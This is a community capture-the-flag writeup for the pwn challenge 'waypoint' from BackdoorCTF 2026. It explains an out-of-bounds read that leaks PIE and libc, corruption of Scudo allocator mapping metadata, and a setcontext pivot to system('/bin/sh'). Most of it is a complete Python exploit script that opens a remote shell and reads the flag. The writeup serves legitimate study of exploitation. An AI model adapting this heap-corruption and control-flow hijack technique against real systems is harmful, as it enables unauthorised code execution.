# Writeup — waypoint (Pwn, 445 pts)

> **Source:** [krauq — BackdoorCTF 2026](https://ctf.krauq.com/backdoorctf-2026) (community writeup).
> Text and code are the author's; only paths and local-run notes were adapted to this archive.

- **Challenge:** Pwn / waypoint — 445 pts, 169 solves · [`../description.md`](../description.md)
- **Handout:** [`../files/`](../files) (1 file)
- **Local instance:** `nc 127.0.0.1 6026` — original endpoint is offline; see [`../recreate/`](../recreate)
- **Run it:** `cd "Pwn/waypoint/recreate/server" && socat -T600 TCP-LISTEN:6026,reuseaddr,fork EXEC:"./run.sh"`
- **Note:** the scripts below still point at the original host (`136.71.x.x`); swap in `127.0.0.1` + the local port above to run them against the recreation.

---

## Description

The relay permits allocation and inspection of several object types, then restoration of a saved context.

## Solution

An audit on a 128-byte registered object reads backward into the adjacent channel object. Its callback and write pointer reveal PIE and libc. `calibrate` with a negative offset overwrites Scudo’s cached mapping base and size. Pointing that mapping at the relay workspace, releasing the reserve and requesting 131072-byte alignment returns the forged workspace address. A 4096-byte request bypasses this Scudo path.

After uploading a replacement bookmark context, `wake` called `setcontext` and landed in `system("/bin/sh")`. The remote shell read `/app/flag.txt`.

**Process**

1. Register a 128-byte object beside a channel object. The audit's negative read reaches the neighboring channel callback and write pointer, giving PIE and libc addresses.
2. Call `calibrate` with offset `-48` and length `16` against a reserve. This changes Scudo's cached mapping base and size. Set them to the relay workspace range, release the reserve and request an alignment of 131072 bytes.
3. That large allocation uses the manipulated Scudo path and returns the forged workspace address. A 4096-byte request uses the primary allocator and fails, so allocation size is part of the exploit.
4. Upload the replacement bookmark context before the aligned allocation. `wake` restores it through `setcontext`, reaches `system("/bin/sh")`, and the shell reads the flag.

Builds the waypoint input, tests the memory layout, and sends the successful control-flow payload.

```python
import os
import re
import struct
import subprocess
import sys
import socket

ROOT = os.path.dirname(__file__)
cmd = ['/home/ubu/ctf/sandbox_run.sh', '--dir', os.path.join(ROOT, 'lab'), '--',
       '/usr/bin/env', 'LD_PRELOAD=/challenge/lib/libscudo.so',
       'SCUDO_OPTIONS=release_to_os_interval_ms=-1:allocation_ring_buffer_size=0',
       '/challenge/lib/ld-linux-x86-64.so.2', '--library-path', '/challenge/lib',
       '/challenge/challenge']
remote = '--remote' in sys.argv
if remote:
    sock = socket.create_connection(('136.71.32.116', 6026), timeout=15)
    io = sock.makefile('rwb', buffering=0)
    reader, writer = io, io
else:
    p = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    reader, writer = p.stdout, p.stdin

def recv():
    out = bytearray()
    while not out.endswith(b'waypoint> '):
        c = reader.read(1)
        if not c:
            break
        out += c
    return bytes(out)

def send(s, data=b''):
    writer.write(s.encode() + b'\n' + data)
    writer.flush()
    return recv()

recv()
print(send('assign xyz')[-110:])
for i in range(40):
    send('register 128')
pie = None
libc = None
for i in range(1, 41):
    out = send(f'audit {i} -512 512')
    pos = out.find(b'LINK!!')
    if pos >= 0 and len(out) >= pos + 0x38:
        callback = struct.unpack_from('<Q', out, pos + 0x10)[0]
        if callback & 0xfff == 0x8e0:
            pie = callback - 0x28e0
            libc = struct.unpack_from('<Q', out, pos + 0x18)[0] - 0x11c7f0
            print('PIE', hex(pie), 'audit ID', i)
            print('libc', hex(libc))
            break
if pie is None:
    raise RuntimeError('no PIE leak')
out = send('reserve 131072')
print('reserve', out[-110:])
reserve_id = int(re.search(rb'reserved (0x[0-9a-f]+)', out).group(1), 16)
fake_base = pie + 0xb000
fake_size = 0x21000
out = send(f'calibrate {reserve_id} -48 16', struct.pack('<QQ', fake_base, fake_size))
print('calibrate', out[-110:])
out = send(f'release {reserve_id}')
print('release', out[-110:])
send('bookmark')
payload = bytearray(0x800)
def q(off, value): struct.pack_into('<Q', payload, off, value)
q(0, pie + 0xc010)
q(0x10 + 0x68, pie + 0xc400) # rdi
q(0x10 + 0xa0, pie + 0xc708) # rsp
q(0x10 + 0xa8, libc + 0x58750) # system
q(0x10 + 0xe0, pie + 0xc300) # fpregs
struct.pack_into('<I', payload, 0x10 + 0x1c0, 0x1f80)
q(0x708, libc + 0x45c80) # exit fallback
payload[0x400:0x408] = b'/bin/sh\0'
out = send('upload 2048', payload)
print('upload', out[-110:])
out = send('align 131072')
print('align', out[-160:])
if b'aligned' in out:
    if remote:
        writer.write(b'wake\npwd; ls -la; cat flag* 2>/dev/null; echo WAYPOINT_DONE\n')
        writer.flush()
        data = bytearray()
        while b'WAYPOINT_DONE' not in data and len(data) < 8192:
            ch = reader.read(1)
            if not ch: break
            data += ch
        print('shell output', bytes(data))
    else:
        writer.write(b'wake\necho PWNED\nexit\n')
        writer.flush()
        writer.close()
        print('wake output', reader.read(2048))
        print('stderr', p.stderr.read(400))
        print('rc', p.wait())
    sys.exit()
if remote:
    sock.close()
else:
    writer.close()
    p.terminate()
```

**Flag:** `flag{just_when_i_thought_i_was_out,_they_pull_me_back_in!}`
